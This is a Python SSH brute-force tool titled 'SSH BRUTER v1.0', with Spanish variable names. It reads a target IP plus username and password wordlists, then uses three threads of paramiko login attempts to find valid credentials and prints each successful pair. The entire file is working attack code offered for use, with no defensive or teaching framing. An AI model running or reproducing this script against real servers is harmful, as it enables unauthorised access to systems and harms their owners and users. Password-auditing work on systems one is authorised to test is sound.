import sys
import paramiko
import time
import threading
import queue
import logging
from colorama import Fore, Style, init
init()
logging.getLogger("paramiko").setLevel(logging.CRITICAL)

def banner():
    print(Fore.BLUE + """     
    ╔══════════════════════════════╗
    ║      SSH BRUTER v1.0         ║
    ║   SSH Brute Force Tool       ║
    ║        By: Bapee             ║
    ╚══════════════════════════════╝""" + Style.RESET_ALL)

def obtener_argumentos():
    if len(sys.argv) != 4:
        print("Uso: ...")
        sys.exit()
    return sys.argv[1], sys.argv[2], sys.argv[3]

def ssh_bruter(ip, usuario, contraseña, encontrado):
    cliente = paramiko.SSHClient()
    cliente.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        time.sleep(0.5)
        cliente.connect(ip, port=22, username=usuario, password=contraseña)
        print(Fore.GREEN + f"Conectado: {usuario} / {contraseña}" + Style.RESET_ALL)
        cliente.close()
        encontrado.set()
    except paramiko.AuthenticationException:
        pass
    except paramiko.SSHException:
        time.sleep(1)
        ssh_bruter(ip, usuario, contraseña, encontrado)

def worker(ip, cola, encontrado):
    while not cola.empty() and not encontrado.is_set():
        usuario, contraseña = cola.get()
        ssh_bruter(ip, usuario, contraseña, encontrado)

# Main Code
encontrado = threading.Event()

banner()

ip, usuario, contraseña = obtener_argumentos()

cola = queue.Queue()
hilos = []

with open(usuario) as f_usuarios:
    for users in f_usuarios:
        users = users.strip()
        with open(contraseña) as f_contraseñas:
            for passwd in f_contraseñas:
                passwd = passwd.strip()
                cola.put((users,passwd))

for i in range(1,4):
    hilo = threading.Thread(target=worker, args=(ip, cola, encontrado))
    hilo.start()
    hilos.append(hilo) #Guardar el hilo

for hilo in hilos:
    hilo.join()
